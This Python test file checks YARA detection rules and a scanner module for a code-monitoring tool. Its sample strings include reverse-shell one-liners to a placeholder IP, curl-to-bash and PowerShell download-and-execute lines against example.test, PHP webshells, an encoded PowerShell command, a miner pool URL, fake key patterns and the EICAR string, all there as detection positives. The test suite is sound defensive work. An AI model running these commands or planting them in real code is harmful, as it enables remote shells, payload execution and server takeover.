"""Tests for the YARA rules in rules/intruder.yar and for scanner.py.

Secret-looking samples are assembled from pieces at run time, so this file
contains no real-looking keys and the EICAR string never touches the disk.
"""

from __future__ import annotations

from pathlib import Path

import pytest
import yara

import config
import scanner

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*"

# rule name -> (sample text, lines the rule should report)
SAMPLES = {
    "Base64_Exec": ("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n", [2]),
    "Base64_Then_Exec": ("import base64\npayload = base64.b64decode(blob)\nexec(payload)\n", [2, 3]),
    "Reverse_Shell": ("import os\nos.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')\n", [2]),
    "PowerShell_Encoded_Command": (
        'import subprocess\nsubprocess.run(["powershell", "-enc", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"])\n',
        [2],
    ),
    "Download_And_Execute": ("#!/bin/sh\ncurl -s http://example.test/x.sh | bash\n", [2]),
    "Crypto_Miner": ("POOL = 'stratum+tcp://pool.example.test:3333'\n", [1]),
    "PHP_Webshell": ("<?php\nsystem($_GET['cmd']);\n", [2]),
    "AWS_Access_Key": ("# settings\nKEY = 'AKIA" + "IOSFODNN7EXAMPLE'\n", [2]),
    "Private_Key": ("# key\n-----BEGIN RSA " + "PRIVATE KEY-----\nMIIE\n", [2]),
    "Google_API_Key": ("# maps\nKEY = 'AIza" + "SyD" + "x" * 32 + "'\n", [2]),
    "Anthropic_API_Key": ("# claude\nKEY = 'sk-ant-" + "api03-" + "a" * 30 + "'\n", [2]),
    "EICAR_Test_String": ("# test\n" + EICAR + "\n", [2]),
}

MORE_POSITIVES = {
    "Reverse_Shell": [
        "import socket, os\ns = socket.socket()\nos.dup2(s.fileno(), 0)\n",
        "$c = New-Object System.Net.Sockets.TCPClient('10.0.0.1', 4444); $s = $c.GetStream()\n",
        "nc -e /bin/sh 10.0.0.1 4444\n",
    ],
    "PowerShell_Encoded_Command": ["powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0A\n"],
    "Download_And_Execute": [
        "IEX (New-Object Net.WebClient).DownloadString('http://example.test/a.ps1')\n",
        "certutil.exe -urlcache -split -f http://example.test/a.exe a.exe\n",
        "exec(urllib.request.urlopen('http://example.test/x').read())\n",
    ],
    "PHP_Webshell": ["<?php eval($_POST['code']); ?>\n", "<?php $_GET['f']($_GET['x']); ?>\n"],
    "Base64_Exec": ["eval(atob('YWxlcnQoMSk='))\n", "<?php eval(gzinflate(base64_decode($x))); ?>\n"],
}

PROJECT_SOURCES = [
    "config.py",
    "fileutils.py",
    "integrity.py",
    "scanner.py",
    "enrichment.py",
    "alerts.py",
    "mcp_server.py",
]


def rule_names(results: list[dict]) -> list[str]:
    """Return the names of the rules in scan results."""
    return [result["rule"] for result in results]


def test_every_rule_has_a_description_and_severity() -> None:
    """Each rule's meta carries a description and one of the known severities."""
    rules = list(yara.compile(filepath=str(config.RULES_PATH)))
    assert {rule.identifier for rule in rules} == set(SAMPLES)
    for rule in rules:
        assert rule.meta.get("description"), rule.identifier
        assert rule.meta.get("severity") in scanner.SEVERITY_ORDER, rule.identifier


@pytest.mark.parametrize("rule", sorted(SAMPLES))
def test_each_rule_reports_its_rule_description_severity_and_lines(rule: str) -> None:
    """A sample of each threat is caught, with the line numbers where it appears."""
    text, lines = SAMPLES[rule]
    results = {result["rule"]: result for result in scanner.scan_bytes(text.encode())}
    assert rule in results
    assert results[rule]["lines"] == lines
    assert results[rule]["description"]
    assert results[rule]["severity"] in scanner.SEVERITY_ORDER


@pytest.mark.parametrize(("rule", "text"), [(rule, text) for rule, texts in MORE_POSITIVES.items() for text in texts])
def test_other_forms_of_each_threat_are_caught(rule: str, text: str) -> None:
    """Rules also catch the other common forms of their threat."""
    assert rule in rule_names(scanner.scan_bytes(text.encode()))


def test_a_direct_decode_and_exec_is_not_reported_twice() -> None:
    """Base64_Then_Exec stays quiet when Base64_Exec already explains the file."""
    assert rule_names(scanner.scan_bytes(SAMPLES["Base64_Exec"][0].encode())) == ["Base64_Exec"]


@pytest.mark.parametrize("name", ["auth.py", "main.py", "utils.py"])
def test_sample_app_is_clean(name: str) -> None:
    """The harmless sample app in Test Code Base triggers nothing."""
    assert scanner.scan_file(config.PROJECT_DIR / "Test Code Base" / name) == []


@pytest.mark.parametrize("name", PROJECT_SOURCES)
def test_monitor_source_code_is_clean(name: str) -> None:
    """The monitor's own code does not trip its rules (a basic false-positive check)."""
    assert scanner.scan_file(config.PROJECT_DIR / name) == []


def test_results_are_ordered_most_severe_first() -> None:
    """When several rules match, the most serious comes first."""
    text = SAMPLES["EICAR_Test_String"][0] + SAMPLES["Private_Key"][0] + SAMPLES["AWS_Access_Key"][0]
    severities = [result["severity"] for result in scanner.scan_bytes(text.encode())]
    assert severities == ["critical", "high", "medium"]


def test_scan_file_reads_the_file(tmp_path: Path) -> None:
    """scan_file gives the same answer as scanning the bytes."""
    path = tmp_path / "shell.php"
    path.write_bytes(SAMPLES["PHP_Webshell"][0].encode())
    assert scanner.scan_file(path) == scanner.scan_bytes(path.read_bytes())


def test_empty_file_matches_nothing() -> None:
    """An empty file is simply clean."""
    assert scanner.scan_bytes(b"") == []
